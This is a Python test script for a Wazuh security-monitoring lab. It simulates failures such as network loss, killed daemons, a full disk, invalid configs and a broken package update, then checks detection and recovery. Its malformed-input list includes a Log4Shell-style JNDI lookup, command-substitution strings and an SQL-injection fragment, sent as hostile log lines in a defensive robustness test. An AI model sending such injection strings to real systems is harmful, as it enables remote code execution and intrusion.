"""The eight planned failures of docs/framework.md: is each one noticed, and does the lab recover within the approved limits?

failure_test.py [NAME...]      network killed malformed indexer invalid disk interrupted update silent (all, in this order, by default)
Uses only the Linux server and the Ubuntu endpoint, from their clean snapshots and without internet, and switches both off at the end.
"""

import json
import re
import subprocess
import sys
import tempfile
import time
import uuid
from collections.abc import Callable
from datetime import UTC, datetime
from pathlib import Path

import endpoint_test
import provision
import rules
import rules_test
import verify_lab
from rules import verify

LIMITS = json.loads((provision.LAB.parent / "safeguards/limits.json").read_text(encoding="utf-8"))
# From the table "Failure and recovery" in docs/framework.md. Do not loosen them here.
NOTICED, HEALTHY, LOST_SECONDS, BACKLOG, RESTORED = 120, LIMITS["service_recovery_seconds"]["value"], 60, 300, 1800
OUTAGE = 600
TRIES_A_MINUTE = 120  # my own reading of "limited retries"; the framework gives no number
INDEXER_ERROR = re.compile(r"(?=.*(?:error|warning|critical))(?=.*(?:indexer|9200))", re.I)
FULL = "/var/tmp/hsoc-fill"  # noqa: S108 - inside the lab server
STREAM = "for i in $(seq {n}); do echo \"$(LC_ALL=C date '+%b %e %H:%M:%S') {token} hsocstream[$i]: number $i\" >> /var/log/hsoc-test.log; sleep {every}; done"
ODD = [  # each is hostile or broken in its own way; none may stop anything
    b"no time stamp at all",
    b"",
    b"Dec 24 12:00:01 lab sshd[1]: zero \x00\x00 bytes",
    b"Dec 24 12:00:01 lab sshd[1]: not UTF-8 \xff\xfe\xc3\x28",
    b"Dec 24 12:00:01 lab sshd[1]: " + b"A" * 70_000,
    b"Dec 24 12:00:01 lab sshd[1]: " + b"B" * 5_000_000,
    b'{"a":' * 5000,
    b"<Event xmlns='x'><System><EventID>4624",
    b"Dec 99 99:99:99 lab sshd[-1]: impossible date",
    b"Dec 24 12:00:01 lab sshd[1]: ${jndi:ldap://192.0.2.1/x} $(id) `id` '\"; DROP",
    b"\x1b[2J\x1b]0;title\x07 control codes",
]


def lost_seconds(missing: list[int], every: float) -> float:
    """Length of the longest gap: the time between the last event before it and the first after it."""
    longest = run = 0
    for i, n in enumerate(missing):
        run = run + 1 if i and n == missing[i - 1] + 1 else 1
        longest = max(longest, run)
    return longest * every


def late(value: float | None, limit: float) -> bool:
    """Something that never happened is late too."""
    return value is None or value > limit


def once(got: dict) -> bool:
    return got["arrived"] == got["wanted"] and not got["missing"] and not got["duplicated"]


class Lab:
    def __init__(self, server: provision.Machine, endpoint: provision.Machine) -> None:
        self.server, self.endpoint, self.live = server, endpoint, {}

    def ready(self) -> None:
        """Both machines from clean, proven safe, with the watch, two agents and this repository's rules live."""
        endpoint_test.restore(self.server, verify_lab.CONFIG["SNAPSHOT"])
        self.server.healthy()
        endpoint_test.restore(self.endpoint, "clean")
        for m in (self.server, self.endpoint):
            provision.prove(m)
        self.server.put(provision.LAB / "guest_watch.py", "/home/lab/guest_watch.py")
        provision.say(self.server.ssh("sudo python3 ~/guest_watch.py install", 400).strip().replace("\n", "; "))
        self.server.healthy()
        endpoint_test.enroll(self.server, self.endpoint)
        self.live = rules.act(self.server, "deploy", rules_test.DETECTIONS, "failures")
        self.server.put(provision.LAB / "run_failures.py", "/home/lab/run_failures.py")
        self.quiet()

    def quiet(self) -> None:
        """Wait until the watch sees no problem, so that the next notice can only come from the next failure."""
        end = time.monotonic() + 240
        while seen := json.loads(self.server.ssh('sudo cat /run/lab-watch.json 2>/dev/null || echo \'{"problems": {"watch": "has not looked yet"}}\''))["problems"]:
            if time.monotonic() > end:
                raise provision.Failed(f"the lab is not calm before the test: {seen}")
            time.sleep(5)

    def step(self, *args: str, limit: int = 60) -> dict:
        out = provision.run(
            [provision.BASH, provision.LAB / "lab.sh", "sudo bash ~/run.sh ~/run_failures.py " + " ".join(f"'{a}'" for a in args)], limit + 90, True, self.server.env
        )
        return json.loads(out.stdout.strip().splitlines()[-1])

    def now(self) -> float:
        return float(self.server.ssh("date +%s.%N"))

    def noticed(self, since: float, pattern: str, limit: float = NOTICED) -> float | None:
        """Seconds from SINCE until the server's own log names the problem. Both times come from the server's clock."""
        while True:
            lines = self.server.ssh(f"sudo journalctl -t lab-watch --since @{int(since)} --no-pager -o short-unix").splitlines()
            for x in lines:
                m = re.match(r"^(\d+\.\d+) ", x)
                if m and float(m.group(1)) >= since and re.search(pattern, x):
                    return round(float(m.group(1)) - since)
            if self.now() - since > limit + 15:
                return None
            time.sleep(4)

    def stream(self, m: provision.Machine, n: int, every: float) -> str:
        """Start writing numbered events in the background, and return their mark."""
        token = "hs" + uuid.uuid4().hex[:8]
        script = STREAM.format(n=n, token=token, every=every)
        with tempfile.TemporaryDirectory(dir=provision.ROOT / "tmp") as t:
            f = Path(t) / "stream.sh"
            f.write_text(script + "\n", encoding="utf-8", newline="\n")
            m.put(f, f"/home/lab/{token}.sh")
        m.ssh(f"sudo systemd-run --quiet --collect --unit={token} bash /home/lab/{token}.sh")
        return token

    def ends(self, m: provision.Machine, token: str, limit: int) -> None:
        m.ssh(f"while systemctl is-active --quiet {token}; do sleep 1; done", limit)

    def write(self, m: provision.Machine, data: bytes) -> None:
        out = subprocess.run(
            [provision.BASH, (provision.LAB / "lab.sh").as_posix(), "sudo tee -a /var/log/hsoc-test.log >/dev/null"],
            env=m.env,
            input=data,
            check=False,
            capture_output=True,
            timeout=90,
        )
        if out.returncode:
            raise provision.Failed("the event could not be written")

    def suspicious(self, m: provision.Machine) -> str:
        """Write one real attack line that nothing else contains, and return the part to look for."""
        mark = f"from 192.0.2.77 port {10000 + uuid.uuid4().int % 50000} ssh2 {uuid.uuid4().hex[:8]}"
        stamp = m.ssh("LC_ALL=C date '+%b %e %H:%M:%S'").strip()
        self.write(m, f"{stamp} lab sshd[4242]: Failed password for root {mark}\n".encode())
        return mark

    def detects(self, m: provision.Machine, limit: int = 180) -> dict:
        return self.step("finding", self.suspicious(m), str(limit), limit=limit)


def network(lab: Lab) -> tuple[dict, dict[str, bool]]:
    """The endpoint cannot reach the server for 10 minutes. Its events must wait and then arrive."""
    e, count = lab.endpoint, OUTAGE // 5
    before = lab.detects(e)
    since = lab.now()
    e.ssh("sudo iptables -I OUTPUT -p tcp -d 192.168.56.50 --dport 1517 -j DROP")
    token = lab.stream(e, count, 5)
    seen = lab.noticed(since, r"PROBLEM agent ubuntu-endpoint is disconnected", OUTAGE)
    lab.ends(e, token, OUTAGE + 120)
    mark = lab.suspicious(e)
    time.sleep(max(0, OUTAGE - (lab.now() - since)))
    during = lab.step("arrived", token, str(count), "1")
    length = round(lab.now() - since)
    e.ssh("sudo iptables -D OUTPUT -p tcp -d 192.168.56.50 --dport 1517 -j DROP")
    after = lab.step("arrived", token, str(count), str(BACKLOG), limit=BACKLOG)
    found = lab.step("finding", mark, "180", limit=180)
    return {
        "worked_before": before,
        "outage_seconds": length,
        "noticed_after_s": seen,
        "arrived_during": during["arrived"],
        "after": after,
        "finding_for_an_event_from_the_outage": found,
    }, {
        "worked before": before["findings"] == 1,
        "the outage was real and long enough": during["answered"] and during["arrived"] == 0 and length >= OUTAGE,
        "agent shown as disconnected": not late(seen, OUTAGE),
        "all events arrived within 5 minutes, once": once(after) and not late(after["seconds"], BACKLOG),
        "an attack during the outage was still found": found["findings"] == 1,
    }


def killed(lab: Lab) -> tuple[dict, dict[str, bool]]:
    """Kill the part that analyses events, the part that receives them, and the database, while one event per second comes in."""
    out, checks, s = {}, {}, lab.server
    daemon = "pgrep -of ^/var/wazuh-manager/bin/wazuh-manager-"
    find = {"analysisd": daemon + "analysisd", "remoted": daemon + "remoted", "indexer": "systemctl show -p MainPID --value wazuh-indexer"}
    says = {"analysisd": r"missing:.*analysisd", "remoted": r"missing:.*remoted", "indexer": r"PROBLEM .*(wazuh-indexer crashed|service wazuh-indexer|wazuh-indexer is)"}
    for wait, (name, command) in zip((15, 22, 29), find.items(), strict=True):  # different moments of the agent's 10-second batches
        lab.quiet()
        token = lab.stream(s, 240, 1)
        time.sleep(wait)
        written = int(s.ssh(f"sudo grep -ac {token} /var/log/hsoc-test.log"))
        old = s.ssh(command).strip()
        since = lab.now()
        s.ssh(f"sudo kill -9 {int(old)}; sleep 1; ! test -d /proc/{int(old)}")
        seen = lab.noticed(since, says[name])
        s.healthy(HEALTHY)
        healthy = round(lab.now() - since)
        lab.ends(s, token, 300)
        got = lab.step("arrived", token, "240", "120", limit=120)
        works = lab.detects(s)
        gap = lost_seconds(got["missing"], 1)
        out[name] = {"noticed_after_s": seen, "healthy_after_s": healthy, "events": got, "written_before_the_kill": written, "longest_gap_s": gap, "detects_after": works}
        checks |= {
            f"{name}: noticed within 2 minutes": not late(seen, NOTICED),
            f"{name}: healthy within 10 minutes": healthy <= HEALTHY,
            f"{name}: at most 60 s of events lost": len(got["missing"]) <= LOST_SECONDS,
            f"{name}: detects again": works["findings"] == 1,
        }
    return out, checks


def pids(m: provision.Machine) -> str:
    return m.ssh("pgrep -f '^/var/(wazuh-manager|ossec)/bin/' | sort -n | xargs; systemctl show -p MainPID --value wazuh-indexer")


def malformed(lab: Lab) -> tuple[dict, dict[str, bool]]:
    """Broken, huge and hostile lines, each followed by a good one."""
    before, token = pids(lab.server), "hs" + uuid.uuid4().hex[:8]
    for i, line in enumerate(ODD, 1):
        stamp = lab.server.ssh("LC_ALL=C date '+%b %e %H:%M:%S'").strip()
        lab.write(lab.server, line + b"\n" + f"{stamp} {token} hsocstream[{i}]: good after odd line {i}\n".encode())
    got = lab.step("arrived", token, str(len(ODD)), "90", limit=90)
    works, after = lab.detects(lab.server), pids(lab.server)
    lab.server.healthy(60)
    return {"odd_lines": len(ODD), "good_lines": got, "detects_after": works}, {
        "every good line after an odd one arrived once": once(got),
        "nothing crashed or restarted": before == after,
        "the next attack was found": works["findings"] == 1,
    }


def indexer(lab: Lab) -> tuple[dict, dict[str, bool]]:
    """The database is gone for 3 minutes. Then it returns, and nothing else is touched."""
    s, log = lab.server, "/var/wazuh-manager/logs/wazuh-manager.log"
    start = int(s.ssh(f"sudo cat {log} | wc -l"))
    since = lab.now()
    count = "OUTPUT -o lo -p tcp --dport 9200 --syn -m owner --uid-owner wazuh-manager -j ACCEPT"
    s.ssh("sudo systemctl stop wazuh-indexer", 120)
    s.ssh(f"sudo iptables -I {count}")  # it only counts how often the manager tries again
    token = lab.stream(s, 90, 2)
    seen = lab.noticed(since, r"wazuh-indexer is")
    lab.ends(s, token, 300)
    errors = [x for x in s.ssh(f"sudo tail -n +{start + 1} {log}").splitlines() if INDEXER_ERROR.search(x)]
    minutes = (lab.now() - since) / 60
    tries = int(s.ssh("sudo iptables -L OUTPUT 1 -v -n -x | awk '{print $1}'"))
    s.ssh(f"sudo iptables -D {count}")
    s.ssh("sudo systemctl start wazuh-indexer", 200)
    works = lab.detects(s, 300)
    got = lab.step("arrived", token, "90", "120", limit=120)
    lost = len(got["missing"]) * 2
    return {
        "noticed_after_s": seen,
        "error_lines": len(errors),
        "connection_attempts": tries,
        "attempts_per_minute": round(tries / minutes, 1),
        "example": re.sub(r"^\S+ \S+ ", "", errors[0])[:200] if errors else "",
        "events": got,
        "seconds_of_events_lost": lost,
        "detects_after": works,
    }, {
        "outage noticed": not late(seen, NOTICED),
        "error logged": bool(errors),
        "it tries again, but not endlessly fast": 0 < tries / minutes <= TRIES_A_MINUTE,
        "findings resumed without help": works["findings"] == 1,
        "at most 60 s of events lost": lost <= LOST_SECONDS,
    }


def invalid(lab: Lab) -> tuple[dict, dict[str, bool]]:
    """A set of rules with one wrong rule, and three bad configuration files."""
    s, before = lab.server, lab.step("state")
    with tempfile.TemporaryDirectory(dir=provision.ROOT / "tmp") as t:
        _, broken = rules_test.variants(Path(t))
        try:
            rules.act(s, "deploy", broken, "broken")
            said = ""
        except provision.Failed as e:
            said = str(e)
    conf = "/etc/wazuh-manager/wazuh-manager.conf"
    was, daemons, answers = s.ssh(f"sudo sha256sum {conf}"), pids(s), {}
    for name, change in {
        "broken XML": "$ a <broken",
        "impossible time": "s#<agents_disconnection_time>[^<]*#<agents_disconnection_time>banana#",
        "impossible port": "s#<port>1517<#<port>99999<#",
    }.items():
        s.ssh(f"sudo sed '{change}' {conf} | sudo sh -c 'umask 077; cat > /run/hsoc-bad.conf'; ! sudo cmp -s {conf} /run/hsoc-bad.conf")
        answers[name] = s.ssh("sudo lab-watch apply /run/hsoc-bad.conf; sudo rm -f /run/hsoc-bad.conf", 700).strip()
    after, same, works = lab.step("state"), s.ssh(f"sudo sha256sum {conf}") == was, lab.detects(s)
    s.healthy(60)
    return {"rules_answer": said[-160:], "configuration_answers": {k: v[:200] for k, v in answers.items()}, "manager_restarted": pids(s) != daemons, "detects_after": works}, {
        "wrong rules refused": "live rules were not touched" in said,
        "live rules unchanged": before == after and after["recorded_detector_works"],
        "bad configurations refused or undone": all(a.startswith(("REFUSED", "UNDONE")) and "DOES NOT RUN" not in a for a in answers.values()),
        "configuration file unchanged": same,
        "the previous version still detects": works["findings"] == 1,
    }


def fill(m: provision.Machine, percent: int) -> int:
    """Reserve space until the disk is this full. Reserved blocks are not written, so the laptop's disk does not grow."""
    m.ssh(
        f"set -e; read -r used free < <(df -B1 --output=used,avail / | tail -1); have=$(stat -c %s {FULL} 2>/dev/null || echo 0); "
        f"sudo fallocate -l $(( have + (used + free) * {percent} / 100 - used + 200000000 )) {FULL}",
        120,
    )
    return int(m.ssh("df --output=pcent / | tail -1 | tr -dc 0-9"))


def disk(lab: Lab) -> tuple[dict, dict[str, bool]]:
    """90% full: a warning, and events still flow. 96%: the indexer protects itself. Then the space is freed and nothing else is touched."""
    s = lab.server
    since = lab.now()
    early = fill(s, 86)  # the watch warns from 85%
    try:
        seen = lab.noticed(since, r"PROBLEM the disk is")
        time.sleep(60)  # the indexer looks at the disk every 30 to 60 seconds
        at_86 = lab.step("state")
        at = fill(s, 90)
        first = lab.stream(s, 60, 1)
        lab.ends(s, first, 120)
        flowing, works = lab.step("arrived", first, "60", "90", limit=90), lab.detects(s)
        at_90 = lab.step("state")
        fuller = fill(s, 96)
        end, blocked = time.monotonic() + 240, 0  # the indexer looks at the disk every 30 to 60 seconds
        while not blocked and time.monotonic() < end:
            time.sleep(5)
            blocked = lab.step("state")["blocked_indexes"]
        second = lab.stream(s, 30, 1)
        lab.ends(s, second, 120)
    finally:
        s.ssh(f"sudo rm -f {FULL}")
    freed, again = lab.now(), lab.detects(s, 300)
    back = round(lab.now() - freed)
    while_full = lab.step("arrived", second, "30", "120", limit=120)
    left = lab.step("state")
    while (left["blocked_indexes"] or left["new_indexes_refused"]) and lab.now() - freed < HEALTHY:
        time.sleep(5)
        left = lab.step("state")
    lifted = round(lab.now() - freed)
    return {
        "first_percent": early,
        "full_percent": at,
        "warned_after_s": seen,
        "events_at_90": flowing,
        "detects_at_90": works,
        "fuller_percent": fuller,
        "indexes_blocked_at_96": blocked,
        "events_while_blocked": while_full,
        "detects_after_freeing": again,
        "working_again_after_s": back,
        "new_indexes_refused_at_90": at_90["new_indexes_refused"],
        "every_block_lifted_after_s": lifted,
        "indexes_still_blocked": left["blocked_indexes"],
    }, {
        "the disk really was that full": at >= 90 and fuller >= 95,
        "the indexer really stopped writing": blocked > 0,
        "warned within 2 minutes": not late(seen, NOTICED),
        "the warning came before writes stopped": seen is not None and not at_86["blocked_indexes"] and not at_86["new_indexes_refused"],
        "nothing lost at 90%": not at_90["blocked_indexes"] and once(flowing) and works["findings"] == 1,
        "events flow again after freeing space": again["findings"] == 1,
        "every block lifted by itself": not left["blocked_indexes"] and not left["new_indexes_refused"],
    }


def interrupted(lab: Lab) -> tuple[dict, dict[str, bool]]:
    """Kill a deployment while it only tests, then kill one that already replaced the detector, then run it again."""
    s, out, checks = lab.server, {}, {}
    first = lab.step("state")
    with tempfile.TemporaryDirectory(dir=provision.ROOT / "tmp") as t:
        changed, _ = rules_test.variants(Path(t))
        archive = subprocess.run(["tar", "-C", str(changed), "-cf", "-", "."], check=True, capture_output=True, timeout=60).stdout
        subprocess.run(
            [provision.BASH, (provision.LAB / "lab.sh").as_posix(), "rm -rf ~/detections && mkdir ~/detections && tar -C ~/detections -xf -"],
            input=archive,
            check=True,
            capture_output=True,
            timeout=60,
            env=s.env,
        )
        start = "sudo systemd-run --quiet --collect --unit=hsoc-deploy bash /home/lab/run.sh /home/lab/run_rules.py deploy second"
        # Exit code 9 if there was nothing left to interrupt, because then the test would prove nothing.
        stop = "p=$(systemctl show -p MainPID --value hsoc-deploy); [ \"$p\" -gt 0 ] || exit 9; sudo kill -9 $p || exit 9; sleep 1; ! test -d /proc/$p"
        s.ssh(f"{start}; sleep 4; {stop}")
        early, works = lab.step("state"), lab.detects(s)
        out["killed_while_testing"] = {"state": early, "detects": works}
        checks["killed while testing: the old rules stay live and work"] = early == first and works["findings"] == 1
        lab.quiet()
        since = lab.now()
        s.ssh(start)
        end = time.monotonic() + 240
        while lab.step("state")["recorded_detector_works"]:
            if time.monotonic() > end:
                raise provision.Failed("the deployment never replaced the detector")
        s.ssh(stop)
        middle = lab.step("state")
        seen = lab.noticed(since, r"PROBLEM no detections are running", 300)
        out["killed_while_switching"] = {"state": middle, "noticed_after_s": seen}
        checks |= {
            "killed while switching: the new set is not called live": middle["set"] == first["set"] and not middle["recorded_detector_works"],
            "the missing detections were noticed": seen is not None,
        }
        one, two = rules.act(s, "deploy", changed, "second"), rules.act(s, "deploy", changed, "second")
    last, works = lab.step("state"), lab.detects(s)
    out["after_running_again"] = {"state": last, "detects": works, "third_run_changed_nothing": two.get("unchanged", False)}
    checks |= {
        "running it again finishes the job": last["set"] == one["set"] != first["set"]
        and last["detectors"] == 1
        and last["recorded_detector_works"]
        and works["findings"] == 1,
        "running it once more changes nothing": two.get("unchanged") is True and two["set"] == one["set"],
    }
    return out, checks


BAD_UPDATE = """set -e; d=$(mktemp -d); mkdir -p $d/p/DEBIAN $d/p/usr/share/hsoc
printf 'Package: wazuh-manager\\nVersion: 5.0.0-99\\nArchitecture: amd64\\nMaintainer: lab\\nDescription: a broken update made for a test\\n' > $d/p/DEBIAN/control
printf '#!/bin/sh\\nexit 1\\n' > $d/p/DEBIAN/postinst; chmod 755 $d/p/DEBIAN/postinst; dpkg-deb -b $d/p $d/bad.deb >/dev/null
set +e
for n in $(seq 30); do LC_ALL=C timeout 200 dpkg -i $d/bad.deb >$d/log 2>&1; r=$?; grep -q "lock was locked by another process" $d/log || break; sleep 2; done
echo "dpkg $r"
"""


def update(lab: Lab) -> tuple[dict, dict[str, bool]]:
    """A broken Wazuh package is installed over the good one. Go back to the snapshot and prove that the lab works."""
    s = lab.server
    with tempfile.TemporaryDirectory(dir=provision.ROOT / "tmp") as t:
        f = Path(t) / "bad.sh"
        f.write_text(BAD_UPDATE, encoding="utf-8", newline="\n")
        s.put(f, "/home/lab/bad.sh")
    since = lab.now()
    said = s.ssh("sudo bash ~/bad.sh", 260).strip().splitlines()[-1]
    seen = lab.noticed(since, r"PROBLEM the package wazuh-manager is not fully installed")
    health = provision.run([provision.BASH, provision.LAB / "lab.sh", "sudo bash ~/health.sh"], 90, False, s.env)
    broken = health.returncode == 1 and "FAIL packages fully installed" in health.stdout
    begin = time.monotonic()
    lab.ready()
    works = lab.detects(s)
    fast = provision.run([sys.executable, provision.LAB.parent / "tools/verify.py", "fast"], 400, False).stdout.strip().splitlines()
    took = round(time.monotonic() - begin)
    return {
        "update_said": said,
        "noticed_after_s": seen,
        "restored_and_proven_after_s": took,
        "detects_after": works,
        "fast_checks": re.sub(r" Evidence.*", "", fast[-1]) if fast else "",
    }, {
        "the update stopped with an error": said == "dpkg 1",
        "it really broke the server": broken,
        "the damage was noticed": seen is not None,
        "working again within 30 minutes": took <= RESTORED and works["findings"] == 1,
        "all fast checks pass": bool(fast) and fast[-1].startswith("fast: PASS"),
    }


def silent(lab: Lab) -> tuple[dict, dict[str, bool]]:
    """The framework's extra test: an agent is stopped, as an attacker would do. Someone must be told that its data is missing."""
    since = lab.now()
    lab.endpoint.ssh("sudo systemctl stop wazuh-agent", 90)
    seen = lab.noticed(since, r"PROBLEM agent ubuntu-endpoint is", 240)
    lab.endpoint.ssh("sudo systemctl start wazuh-agent", 90)
    back = lab.noticed(since, r"SOLVED agent ubuntu-endpoint", 400)
    works = lab.detects(lab.endpoint)
    return {"noticed_after_s": seen, "solved_after_s": back, "detects_after": works}, {
        "the silence was noticed": seen is not None,
        "the return was noticed": back is not None,
        "it detects again": works["findings"] == 1,
    }


TESTS: dict[str, Callable[[Lab], tuple[dict, dict[str, bool]]]] = {
    "network": network,
    "killed": killed,
    "malformed": malformed,
    "indexer": indexer,
    "invalid": invalid,
    "disk": disk,
    "interrupted": interrupted,
    "update": update,
    "silent": silent,
}


def main() -> int:
    names = sys.argv[1:] or list(TESTS)
    if not set(names) <= set(TESTS):
        print(__doc__)
        return 2
    server, endpoint = provision.Machine(verify_lab.CONFIG["VM"], 4), provision.Machine(verify_lab.CONFIG["ENDPOINT"], 2)
    lab, began = Lab(server, endpoint), verify.version()
    out: dict = {"mode": "failures", "started": datetime.now(UTC).isoformat(timespec="seconds"), "tests": {}}
    errors, fresh = (provision.Failed, subprocess.SubprocessError, OSError, LookupError, ValueError), False
    try:
        for name in names:
            begin = time.monotonic()
            try:
                if not fresh:
                    lab.ready()
                    fresh = True
                lab.quiet()
                measured, checks = TESTS[name](lab)
                row = {"passed": bool(checks) and all(checks.values()), "checks": checks, "measured": measured}
            except errors as e:
                row = {"passed": False, "error": f"{type(e).__name__}: {str(e)[:500]}"}
            fresh = fresh and row["passed"]  # after a failure the next test starts from a clean lab again
            out["tests"][name] = row | {"minutes": round((time.monotonic() - begin) / 60, 1)}
            provision.say(f"{name}: {'PASS' if row['passed'] else 'FAIL ' + str(row.get('error') or [k for k, v in row['checks'].items() if not v])}")
        try:
            for m in (server, endpoint):
                provision.prove(m)
        except errors as e:
            out["end_error"] = str(e)[:300]
    finally:
        for m in (endpoint, server):
            try:
                provision.run([provision.BASH, provision.LAB / "vm.sh", "stop"], 200, True, m.env)
            except provision.Failed as e:
                out["stop_error"] = f"{m.name}: {str(e)[:200]}"
    ended = verify.version()
    out.update(
        passed=all(r["passed"] for r in out["tests"].values()) and "end_error" not in out and "stop_error" not in out,
        complete=set(names) == set(TESTS),
        commit=ended if ended == began else f"{began}, changed during the run",
        finished=datetime.now(UTC).isoformat(timespec="seconds"),
    )
    path = provision.ROOT / "logs/verify" / f"{datetime.now(UTC):%Y%m%dT%H%M%S}-failures.json"
    path.write_text(json.dumps(out, indent=1) + "\n", encoding="utf-8")
    print(f"\nfailure tests: {'PASS' if out['passed'] else 'FAIL'}, {sum(r['passed'] for r in out['tests'].values())} of {len(names)}. Evidence: {path.as_posix()}")
    return 0 if out["passed"] else 1


if __name__ == "__main__":
    sys.exit(main())
